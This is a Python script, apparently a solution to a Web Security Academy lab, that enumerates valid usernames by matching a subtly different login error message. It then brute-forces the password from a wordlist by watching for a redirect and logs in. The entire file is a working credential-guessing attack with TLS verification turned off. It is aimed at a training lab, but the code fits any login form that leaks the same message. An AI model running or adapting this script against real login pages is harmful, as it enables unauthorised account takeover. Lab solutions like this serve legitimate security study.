# python authentication_solution_2.py -t https://0a3200e103c7b04e813c256e00530033.web-security-academy.net/ -U credentials\usernames.txt -P credentials\passwords.txt --proxy http://127.0.0.1:8080

import httpx
import re
import argparse

class AuthenticationExploit:
    def __init__(self, target_url, usernames, passwords, proxy=None):
        self.url = target_url.rstrip('/')
        self.usernames = usernames
        self.passwords = passwords
        
        # Tạo httpx Client với HTTP/2
        self.session = httpx.Client(
            http2=True,           # Bật HTTP/2
            timeout=30,           # Timeout 30s
            verify=False,         # Tắt SSL verify
            proxy=proxy,          # Proxy (1 string)
            follow_redirects=False # Tự động follow redirect
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def open_file(self, path):
        try:
            with open(path, "r") as file:
                return [line.strip() for line in file.readlines()]
        except FileNotFoundError:
            print(f"[-] Không tìm thấy file: {path}")

    def login(self, username, password, follow_redirects=False):
        login_url = f"{self.url}/login"

        print(f"[*] Login with username: {username} and password: {password}")
        data = {
            "username": username,
            "password": password,
        }

        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        
        return res

    def username_enum(self):
        file_usernames = self.open_file(self.usernames)
        password_dummy = 'test'
        for username in file_usernames:
            res = self.login(username=username, password=password_dummy, follow_redirects=False)
            match = re.findall(r"\bInvalid username or password\s<\/p>", res.text)
            print(f"[-] DEBUG: {match}")
            if match:
                print(f"[*] Found username: {username}")
                return username
        return None

    def brute_force_password(self, username):
        file_passwords = self.open_file(self.passwords)
        for password in file_passwords:
            res = self.login(username=username, password=password, follow_redirects=False)
            if res.status_code == 302:
                print(f"[*] Found password: {password}")
                return password
        return None


def main():
    parser = argparse.ArgumentParser(description="Lab: Username enumeration via subtly different responses")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-U", "--usernames", required=True, help="Usernames wordlist")
    parser.add_argument("-P", "--passwords", required=True, help="Password wordlist")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = AuthenticationExploit(args.target, args.usernames, args.passwords, args.proxy)
    username = exploit_bot.username_enum()
    password = exploit_bot.brute_force_password(username=username)
    res = exploit_bot.login(username=username, password=password, follow_redirects=True)
    if 'Log out' in res.text:
        print(f"[*] Solved lab!")

if __name__ == "__main__":
    main()

